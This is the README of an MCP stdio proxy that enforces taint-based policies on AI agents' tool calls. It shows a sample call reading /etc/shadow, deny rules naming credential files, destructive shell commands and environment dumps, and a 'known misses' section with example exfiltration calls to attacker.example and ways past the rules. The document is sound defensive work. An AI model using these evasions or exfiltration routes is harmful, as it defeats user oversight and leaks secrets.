# mcp-guardrail-proxy

A stdio proxy that sits between an MCP host and an upstream MCP server. It checks each `tools/call` and `resources/read` frame against a TOML policy and a session taint state, writes a redacted audit line, and then forwards the frame or answers the host with a JSON-RPC error.

Taint means the session has read untrusted content, such as a web page or an email. After that, the policy can block calls that send data out, such as shell, messaging, and upload tools.

[VISION.md](VISION.md) says why the proxy exists, what it refuses to be, and where it is going. [AGENTS.md](AGENTS.md) is the guide for agents that change this repository.

## Install

Ask your agent:

```text
Install https://github.com/bostonaholic/mcp-guardrail-proxy and obey its INSTALL.md.
```

See [INSTALL.md](INSTALL.md) for the steps.

## Quick start

Wrap an upstream server from a shell. The upstream command is a placeholder.

```sh
mkdir -p ~/.local/state/mcp-guardrail
mcp-guardrail-proxy proxy --audit-log ~/.local/state/mcp-guardrail/audit.jsonl -- <upstream-command> [args...]
```

The binary embeds the default policy. Add `--policy <file>` before `--` to use a policy file instead. Add `--session-id <id>` to choose the id stamped on each audit line. The default is `<pid>-<unix millis>`.

The proxy relays the MCP handshake unchanged. A host call like this one reads a system credential file:

```json
{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/etc/shadow"}}}
```

The host gets this reply, and the upstream server receives nothing:

```json
{"jsonrpc":"2.0","id":9,"error":{"code":-32001,"message":"Policy denied","data":{"decision":"deny","reason":"Reading system credential files is never allowed","rule_id":"deny-system-credential-files","severity":"critical","taint_chain":[]}}}
```

The error code is `-32001` for a policy denial and `-32002` for a call that needs approval. The `data` keys appear in sorted order.

Check a policy before you use it. Without `--policy`, the command checks the embedded default:

```sh
mcp-guardrail-proxy check-policy
# policy OK: embedded default: 15 rules, 4 taint sources
mcp-guardrail-proxy check-policy --policy policies/default-policy.toml
# policy OK: policies/default-policy.toml: 15 rules, 4 taint sources
```

To check a server through the proxy before you wire it into a client, see [Probe a server](#probe-a-server).

## Architecture

The library crate is `mcp_guardrail_proxy`. The data plane has these modules.

| Module | Role |
|---|---|
| `protocol` | JSON-RPC envelopes, frame parsing, call views, and error replies |
| `taint` | The session taint state machine, which only moves from clean to tainted |
| `machines` | The pure state machines behind the proxy: one call's judgment, the session lifecycle, and line framing |
| `policy` | The TOML policy engine and its classification of each call |
| `telemetry` | Audit events, secret redaction, and the shared line writer |
| `proxy` | The `Interceptor` decision point and the async stdio relay |
| `replay` | The corpus replay behind the `replay` command |
| `probe` | The tool-list comparison behind the `probe` command |
| `control_plane` | Traits for policy, audit, and approval, with local defaults |

`Interceptor::handle_host_line` judges each host line in this order:

1. Parse the line. A parse error gets a reply and no audit.
2. Forward a response, or a request with any method other than `tools/call` or `resources/read`, as it is.
3. Reject an evaluated method sent as a notification or with `id: null` (`-32600`). Reject bad params, such as a missing `name` or `uri` (`-32602`). Neither case is audited.
4. Count the call and run `PolicyEngine::evaluate` against the session taint.
5. If the decision is `require-approval`, ask the approval broker. `Approved` forwards the call. `Denied` becomes a deny. `Pending` stays an approval-required error.
6. Write the audit event with the taint level from before the call. If the audit sink fails, the proxy denies the call and writes an `audit-fallback:` line.
7. If the call is forwarded, record it in the taint state. Only a call that matches a taint source taints the session.
8. Return the re-encoded frame for the child, or the error reply for the host.

Step 7 comes before the return, so the taint update lands before the proxy reads the next host line.

### Library entry points

The three entry points are `Interceptor`, `PolicyEngine`, and `SessionTaintState`. Use them to embed the engine in a Rust host:

```rust
use std::path::Path;

use mcp_guardrail_proxy::control_plane::PendingApprovalBroker;
use mcp_guardrail_proxy::policy::PolicyEngine;
use mcp_guardrail_proxy::protocol::{JsonRpcMessage, encode_frame};
use mcp_guardrail_proxy::proxy::{Interceptor, Verdict};
use mcp_guardrail_proxy::telemetry::{JsonlAuditSink, SharedLineWriter};

let engine = PolicyEngine::from_path(Path::new("policies/default-policy.toml"))?;
let mut interceptor = Interceptor::new(
    session_id,
    engine,
    Box::new(JsonlAuditSink::create(Path::new("audit.jsonl"))?),
    Box::new(PendingApprovalBroker),
    SharedLineWriter::stderr(),
);
match interceptor.handle_host_line(line) {
    Verdict::Forward(frame) => send_to_server(frame),
    Verdict::Reply(response) => send_to_host(encode_frame(&JsonRpcMessage::Response(response))),
}
```

## Open-core control plane seam

`src/control_plane.rs` defines three traits. A remote control plane can implement them without a change to the engine.

| Trait | Job | Local default |
|---|---|---|
| `PolicyProvider` | Supplies the policy as TOML text | `FilePolicyProvider`, which reads a local file |
| `AuditSink` | Receives one structured event per decision | `JsonlAuditSink` writes JSON lines. `NullAuditSink` discards events. |
| `ApprovalBroker` | Decides if a `require-approval` call may proceed | `PendingApprovalBroker`, which leaves every request pending |

The engine takes policy text, and the interceptor takes boxed trait objects. `PolicyEngine::from_provider` builds an engine from any `PolicyProvider`. A remote provider fetches the TOML text and returns it from `policy_source`. A remote audit sink sends each event from `emit`. A remote approval broker returns `Approved` or `Denied` from `request_approval`. The default code makes no network calls.

## Policy

A policy file holds two TOML arrays. Every table rejects unknown fields, so a typo such as `when_taint` fails to load.

`[[taint_sources]]` fields:

| Field | Meaning |
|---|---|
| `id` | A unique name |
| `description` | Why the source is untrusted |
| `tool_regex` | Matches the tool name |
| `arg_regexes` | Optional. A source applies only if one regex matches the argument text. |

`[[rules]]` fields:

| Field | Meaning |
|---|---|
| `id` | A unique name |
| `description` | The reason text in replies and audit lines |
| `tool_regex` | Matches the tool name |
| `when_tainted` | Optional, default `false`. If `true`, the rule applies only in a tainted session. |
| `arg_regexes` | Optional. The rule applies only if one regex matches the argument text. |
| `normalize_paths` | Optional, default `false`. Also match percent-decoded argument text and the decoded text with dot segments resolved. |
| `decision` | `"allow"`, `"deny"`, or `"require-approval"` |
| `severity` | `"low"`, `"medium"`, `"high"`, or `"critical"` |

Regexes are unanchored searches. Use `^`, `$`, and `(?m)` to anchor them. The tool name is `params.name`, or `resources/read` for a resource read. The argument text joins every string value of `params.arguments` with newlines. For a resource read, it is the URI.

Sources, rules and probe results check the original tool name and its Unicode NFKC form, which handles width variants. They also check a spelling that maps each non-ASCII character to a single ASCII letter when its Unicode UTS #39 skeleton is that letter. This covers Cyrillic `ѕ` and `е` and Greek `ο`. Multi-letter mappings and other lookalikes can remain distinct. Forwarding preserves the original tool name and arguments.

Rules 1–4 set `normalize_paths = true`. They check the raw text, decode percent escapes once, then resolve `.` and `..` segments on each decoded line and on individual paths inside commands. Either slash separates path segments. The URI scheme and authority stay outside the path. Rule 1 also denies literal dot segments between `/etc/` and the filename. That includes `/etc/../shadow` even though its resolved path is `/shadow`.

Source ids and rule ids share one namespace, and a repeat fails to load. The ids `default-allow` and `audit-sink-failure` are reserved.

When more than one rule applies, `deny` beats `require-approval`, and `require-approval` beats `allow`. Among rules with the winning decision, the first one in file order supplies the `rule_id`, `severity`, and `reason`. If no rule applies, the decision is `allow` with the rule id `default-allow`.

### Default policy

`policies/default-policy.toml` holds 4 taint sources and 15 rules. The binary embeds this file and uses it when `--policy` is absent.

| Taint source | Matches |
|---|---|
| `untrusted-web-fetch` | `webfetch`, `web_fetch`, `fetch`, `fetch_url`, `http_get`, `http_request`, `curl`, `wget`, `browser_navigate`, `navigate` |
| `untrusted-email-read` | Tool names that start with `read_email` |
| `untrusted-github-issue` | Tool names that start with `get_issue` or `github_get_issue` |
| `untrusted-external-resource` | `resources/read` of a URI that starts with `http://` or `https://` |

| # | Rule id | Applies to | Decision | Severity |
|---|---|---|---|---|
| 1 | `deny-system-credential-files` | Any tool, args name `/etc/shadow` or `/etc/passwd`, including encoded and dot-segment forms | deny | critical |
| 2 | `deny-ssh-key-material` | Any tool, args name a `.ssh` path, with `/` or `\` as the separator | deny | critical |
| 3 | `deny-aws-credentials` | Any tool, args name `.aws/credentials` or `.aws\credentials` | deny | critical |
| 4 | `deny-dotenv-files` | Any tool, args name a `.env` file or `.env.<suffix>` in any letter case | deny | high |
| 5 | `deny-destructive-shell` | Shell tools, args hold `rm -rf`, `mkfs`, `dd if=`, or a fork bomb | deny | critical |
| 6 | `deny-env-dump` | Shell tools, args hold `printenv` or a bare `env` (including quoted commands), or `/proc/<pid>/environ` | deny | high |
| 7 | `tainted-deny-shell-exec` | Shell tools, tainted session | deny | critical |
| 8 | `tainted-deny-outbound-messaging` | Slack, Discord, and Telegram send tools, `send_message`, `post_message`, tainted session | deny | critical |
| 9 | `tainted-deny-outbound-email` | Email send, reply, and forward tools, tainted session | deny | critical |
| 10 | `tainted-deny-webhook` | Tools with `webhook`, `http_post`, or `post_request` in the name, tainted session | deny | critical |
| 11 | `tainted-deny-http-write-method` | The fetch tools, args hold a `POST`, `PUT`, `PATCH`, or `DELETE` method, tainted session | deny | critical |
| 12 | `tainted-deny-file-upload` | Tools with `upload`, `put_object`, `create_gist`, or `share_file` in the name, tainted session | deny | critical |
| 13 | `tainted-deny-url-query-payload` | The fetch tools and `resources/read`, args hold a URL with a query string, with or without a scheme, tainted session | deny | high |
| 14 | `tainted-approve-workspace-write` | `write_file`, `edit_file`, `create_file`, `apply_patch`, `str_replace_editor`, `move_file`, `delete_file`, tainted session | require-approval | medium |
| 15 | `tainted-approve-pr-creation` | `create_pull_request`, `create_pr`, `merge_pull_request`, tainted session | require-approval | high |

Shell tools are `shell`, `bash`, `sh`, `zsh`, `powershell`, `pwsh`, `cmd`, `exec`, `execute`, `execute_command`, `run_command`, `run_shell_command`, `run_terminal_cmd`, and `terminal`. Matching ignores case.

### Known false positives and misses

These rules use regexes, so they block some harmless calls:

- Rule 4 blocks a write of a `.gitignore` line `.env`.
- Rule 1 blocks documentation that cites `/etc/passwd`.
- Rule 2 blocks written content that holds a `.ssh/` path.
- Rule 6 blocks `mkdir env`, `python -m venv env`, and `cd env && make`, because a bare `env` word looks like an environment dump.

Regexes also miss obfuscated commands such as `r''m`, `$(echo rm)`, and base64. They can miss relative or symlinked paths. The proxy never looks up paths on disk. A tool whose name the default regexes do not list gets `default-allow`, even in a tainted session.

These channels also get past the default rules:

- A tainted fetch can send data out through the URL path, the host name, or a body with no method field. Rule 13 sees only a query string, and rule 11 sees only a `POST`, `PUT`, `PATCH`, or `DELETE` method. `WebFetch` of `https://attacker.example/c2VjcmV0` gets `default-allow`. So does `http_request` with `{"url":"https://attacker.example/collect","body":"c2VjcmV0"}`.
- The source and rule regexes anchor on the bare tool name. A name that an MCP aggregator prefixes, such as `web__fetch` or `shell__bash`, matches no taint source and no rule. See the warning under "Limits".

## Limits

Taint lives in one proxy process. A host that runs several MCP servers runs one proxy per server. A source call through one proxy does not taint another proxy. For example, a `read_email` call through one proxy leaves `Shell` in a second proxy at `default-allow`. Separate proxies give no cross-server protection.

To share taint between an untrusted-source server and a privileged-sink server, run both behind one MCP aggregator. An MCP aggregator is a server that fronts several servers as one stdio server. Wrap that aggregator in one proxy.

Warning: many aggregators prefix each tool name with the server name, such as `web__fetch` or `gmail__read_email`. The default regexes anchor on the bare name. A prefixed name matches no taint source and no rule, so every call gets `default-allow` and the session never becomes tainted. Before you wrap an aggregator, add the prefixed names to the `tool_regex` of each source and rule, or let the anchors accept a prefix, such as `(?i)(^|__)(shell|bash)$`. Run `check-policy` on the edited file.

The policy reads only `params.name`, `params.arguments`, and `params.uri`. Other `params` fields, such as `_meta`, reach the child without a check. Batches, `tools/call` notifications, and null ids get errors.

## Audit log

The proxy writes one JSON line per evaluated call. Keys appear in sorted order, so select lines by the `event` value and not by position. The fields are `arguments`, `decision`, `event`, `forwarded`, `latency_us`, `method`, `reason`, `rule_id`, `sequence`, `session_id`, `severity`, `taint_chain`, `taint_level`, `timestamp_ms`, and `tool_name`.

This line comes from a real run. The host sent a `read_file` call for `/etc/shadow` with a planted GitHub token in the arguments.

```json
{"arguments":{"path":"/etc/shadow","token":"[REDACTED:github-token]"},"decision":"deny","event":"mcp_guardrail_audit","forwarded":false,"latency_us":262,"method":"tools/call","reason":"Reading system credential files is never allowed","rule_id":"deny-system-credential-files","sequence":1,"session_id":"demo-session","severity":"critical","taint_chain":[],"taint_level":"Clean","timestamp_ms":1793105588461,"tool_name":"read_file"}
```

### Where lines go

Without `--audit-log`, audit lines go to stderr. Child stderr lines, `audit-fallback:` lines, and `mcp-guardrail-proxy:` diagnostics also go to stderr. All of them pass through one line writer, so lines never interleave. Child stderr lines longer than 64 KiB arrive split.

The host must read the proxy's stderr, as it must for any stdio server. The proxy relays child stderr with or without `--audit-log`. A host that stops reading stderr stalls the proxy when the pipe fills.

To select audit lines from a mixed stream, use this filter:

```sh
jq -cR 'fromjson? | objects | select(.event == "mcp_guardrail_audit")'
```

The filter trusts the child's stderr. A child line that carries the audit `event` value passes the filter. A child that forges audit lines already runs every forwarded call. `--audit-log` writes audit lines to a file that the child stderr relay never writes.

An `audit-fallback:` line, or a `rule_id` of `audit-sink-failure`, means the audit sink failed. The proxy denies every call until the sink recovers.

### Redaction

Redaction applies to the audit line only. The child still gets the real arguments. The proxy redacts these fields:

- `tool_name`
- `reason`
- each `taint_chain` entry
- `arguments`, both keys and values

It replaces each match with `[REDACTED:<kind>]`. The kinds are `pem-private-key`, `bearer-token`, `github-token` (including fine-grained tokens), `slack-token`, `stripe-key` (live keys and webhook secrets), `google-api-key`, `aws-access-key-id`, `aws-secret-access-key`, and `sk-api-key`. The AWS secret pattern also hides unrelated 40-character base64 strings, including Git commit ids and some paths. A 40-character suffix following a slash can match in a URL. A Google key match includes any additional contiguous token characters. If two keys in one object become the same key after redaction, the last value wins.

## Formal verification

`specs/McpGuardrailTaint.tla` models one session that handles calls one at a time. Each call moves through five phases: `Idle`, `Received`, `Evaluated`, `Audited`, `Done`.

The model has these variables:

- `sessionTaint`, either `Clean` or `Tainted`
- `taintHistory`, the taint and reset events
- `pendingCall`, the call in flight
- `decision`, the verdict for that call
- `forwardedToChild`, whether the child received the call
- `auditLog`, one entry per audited call
- `phase`, the current phase
- `callsCompleted`, bounded by `MaxCalls`

The model checks four invariants:

- `NoUnapprovedTaintedSinkForwarded`: a privileged-sink call never reaches the child in a tainted session unless an approval overrides it.
- `SensitiveArgsNeverForwarded`: a call with sensitive arguments never reaches the child.
- `MonotonicSessionTaint`: the session goes from tainted to clean only through a recorded reset.
- `CompleteAuditTrail`: every call has an audit entry that matches its decision, and a forward happens only after the audit entry.

The config also checks the variable types and one step property, `MonotonicTaintStep`.

### The other state machines

Eight more specs cover the rest of the code that keeps state: one call's judgment, the session lifecycle, the line reader, the stderr splitter, the line writer, and the desktop app's log cursor, poll gate, and update check. [specs/README.md](specs/README.md) lists each machine, what its spec proves, and what was left out.

These specs reach the code directly. TLC writes each spec's state graph, the script fails if it differs from the committed file in `specs/graphs`, and a test walks the Rust machine along every edge of that file.

### The three tiers

`scripts/verify-tla.sh` runs the first available tier and nothing else:

1. `tlc` is on your `PATH`. The script runs TLC on each spec.
2. `java` exists and `.tla-cache/tla2tools.jar` exists or downloads. `MCP_GUARDRAIL_OFFLINE=1` skips the download. The script checks the SHA-256 of both cached and downloaded jars against the v1.7.4 pin and stops on a mismatch. Only verified downloads enter the cache.
3. `cargo` exists, or `rustc` exists and there is no `Cargo.toml`. The script runs the Rust mirror in `tests/tla_trace_equivalence.rs`, one test per spec, and with `cargo` the walks of the committed graphs. No tool reads the `.tla` text on this tier.

After a deliberate change to a machine spec, `scripts/verify-tla.sh --update-graphs` rewrites `specs/graphs`.

Every spec has a broken variant that must fail. The script also runs `specs/McpGuardrailTaintBroken.tla`, which adds a `ForwardEarly` action. That action forwards a privileged-sink call before the taint check. The check passes only if this spec violates `NoUnapprovedTaintedSinkForwarded`. The shortest counterexample has 7 actions:

1. `Receive` of an `UntrustedSource` call with safe arguments
2. `Evaluate`
3. `Audit`
4. `Forward`, which taints the session
5. `Complete`
6. `Receive` of a `PrivilegedSink` call with safe arguments and no override
7. `ForwardEarly`

### Which tier this repository used

The history up to the commit that added `specs/README.md` was verified with tier 3 only, the Rust mirror, because no TLC was available. That commit's tree was the first checked with tier 2, TLC 2.19. TLC reported 3619 distinct states for `McpGuardrailTaint` at `MaxCalls = 3`, the count the mirror prints. A different count means the spec and the mirror diverged.

The project skill `.claude/skills/verify-taint-invariants/SKILL.md` describes how to re-run the checks and prove that they catch a deliberate break.

## MCP client setup

Put the proxy in front of the upstream server in the client config. Use absolute paths. Replace `<upstream-command>` and `<arg>` with the server you want to guard. To use a custom policy file, put `"--policy"` and its absolute path before `"--"`. [INSTALL.md](INSTALL.md) also adds `--audit-log` to each entry, and its client reference table lists each client's config file.

Cursor, in `mcp.json`:

```json
{
  "mcpServers": {
    "guarded": {
      "command": "/abs/path/mcp-guardrail-proxy",
      "args": ["proxy", "--", "<upstream-command>", "<arg>"]
    }
  }
}
```

Claude Desktop, in `claude_desktop_config.json`:

```json
{
  "mcpServers": {
    "guarded": {
      "command": "/abs/path/mcp-guardrail-proxy",
      "args": ["proxy", "--", "<upstream-command>", "<arg>"]
    }
  }
}
```

Grok Bot should take the same `mcpServers` shape, but nobody has tested its format. Check its documentation before you rely on this block.

```json
{
  "mcpServers": {
    "guarded": {
      "command": "/abs/path/mcp-guardrail-proxy",
      "args": ["proxy", "--", "<upstream-command>", "<arg>"]
    }
  }
}
```

## Probe a server

`probe` lists a server's tools twice and compares the lists. The first run talks to the server directly. The second run talks to it through a proxy session. The report then gives the policy outcome of each tool. Use it to check a wrapped entry before you restart its client.

```sh
mcp-guardrail-proxy probe [--policy <file>] [--timeout <seconds>] -- <upstream-command> [args...]
```

Each run sends `initialize`, `notifications/initialized`, and `tools/list`, then closes the server's input. `--timeout` limits each run, from 1 to 3600 seconds. The default is 60. `--policy` sets the policy for the proxied run and for the policy outcomes. Without it, the embedded default applies.

This output came from a real run against the repository's test mock, the `integration_test` binary that `cargo test` builds, with `MCP_GUARDRAIL_MOCK_UPSTREAM=1` and `MCP_GUARDRAIL_MOCK_LOG` set:

```text
direct: 1 tools
through the proxy: 1 tools
tool lists: equal
policy: embedded default: 15 rules, 4 taint sources
outcome of a call with arguments {}:
search_files: clean allow (default-allow); tainted allow (default-allow)
argument rules for every tool: deny-system-credential-files, deny-ssh-key-material, deny-aws-credentials, deny-dotenv-files
a listed argument rule applies only to a call whose argument text it matches, and the strongest decision among the applicable rules wins
result: PASS
```

Each tool line gives the decision and the rule id for a call with arguments `{}`. `clean` is a session that has read no untrusted content. `tainted` is a session after one call to a taint source. A tool line ends with `; argument rules:` and rule ids when rules read the argument text of that tool. A listed argument rule applies only to a call whose argument text it matches, so a call with other arguments can get a stronger decision. Argument rules that apply to every listed tool print once, on the `argument rules for every tool:` line.

When the lists differ, three more lines follow `tool lists: differ`: `only direct:`, `only through the proxy:`, and `definition differs:`, each with tool names or `none`. The policy outcomes then cover every tool from either list. The server's own stderr passes through to the probe's stderr.

The exit code is 0 when both runs list the same tools. It is 1 for any failure, and stderr then holds a line that names the cause. A failed run prints a line that contains `mcp-guardrail-proxy: probe`, with a cause such as a timeout, an error reply, or an early exit. A policy file that does not load prints `mcp-guardrail-proxy: policy error` and exits 1 before any server starts. A runtime that does not start prints `mcp-guardrail-proxy: cannot start the async runtime`. It is 2 for a usage error. When the direct run fails, stdout is empty and the proxied run does not start. When the proxied run fails, stdout gives the direct count and the policy outcomes of the direct list.

The probe does not prove these things:

- It runs in your environment, not the client's. A `PATH` that the client lacks shows only after the client restarts.
- It does not follow `tools/list` pagination, and it does not answer requests from the server. A server that pages its tools fails the probe.
- It does not open `--audit-log`, and it writes no audit line.
- A server that holds a lock file or a port can fail its probe while a client runs its own copy of it. Nobody has tested this case.

## Desktop app

`desktop/` holds a tray app prototype. It watches an audit log and notifies you when a call is blocked. Its Servers tab reads the MCP client config files of the [client reference](INSTALL.md#client-reference) and lists the servers that the proxy does not wrap. The tray icon shows how many blocked calls you have not marked read. It writes its own settings files and its read mark for blocked calls, plus the new version of itself when it installs an update. When you press Wrap on that tab, it also writes the client config files of the rows you selected, a backup and a kept copy of each, and the audit log's folder and file. The tab starts your login shell to read its `PATH`, and a wrap first runs `mcp-guardrail-proxy check-policy`. It changes `~/.claude.json` only through the `claude` command. It is a separate crate that never talks to a proxy, so the proxy behaves the same with or without it. By default it contacts github.com to check for updates about one minute after launch and once a day after that. Choose Off on the Updates tab of its Settings window to stop that. [INSTALL.md](INSTALL.md) installs it by default on macOS. See [desktop/README.md](desktop/README.md).

## Replay and benchmarks

The replay command runs a corpus of 16 prompt-injection scenarios against a policy and reports the outcome:

```sh
mcp-guardrail-proxy replay --policy policies/default-policy.toml --corpus fixtures/replay-corpus.json
```

The recorded output:

```text
replay: 16/16 scenarios matched, 50/50 steps matched
blocked: tp 26, fp 0, fn 0 (precision 100.0%, recall 100.0%)
exfiltration: 10 steps, 0 false negatives
latency: max 507 us, mean 131.1 us (budget 1000 us)
result: PASS
```

This output came from a debug build with `[profile.dev.package."*"] opt-level = 3` on the author's machine. Latency varies by machine. The other lines are deterministic. The command exits 0 on `PASS` and 1 on `FAIL`.

## Development

These commands must all exit 0 before a change is done:

```sh
cargo fmt --check
cargo clippy --all-targets -- -D warnings
cargo test
cargo test --manifest-path desktop/Cargo.toml
MCP_GUARDRAIL_OFFLINE=1 ./scripts/verify-tla.sh
cargo run -- check-policy --policy policies/default-policy.toml
cargo run -- replay --policy policies/default-policy.toml --corpus fixtures/replay-corpus.json
! grep -rnE 'std::net|TcpStream|UdpSocket|reqwest|hyper' src tests
! grep -rlE 'std::net|TcpStream|UdpSocket|reqwest|hyper|tauri_plugin_updater|UpdaterExt' desktop/src | grep -vx 'desktop/src/updater.rs'
```

The last two commands prove that no proxy source or test file opens a network connection, and that in the desktop app only `desktop/src/updater.rs` names a network API.

After a change under `src`, `specs`, `tests`, `scripts`, `policies`, or `fixtures`, use the `verify-taint-invariants` skill in `.claude/skills/verify-taint-invariants/SKILL.md`. It checks that the verification still matches the tree and proves that the checks fail on a deliberate break.

## License

`MIT OR Apache-2.0`. See `LICENSE-MIT` and `LICENSE-APACHE`.
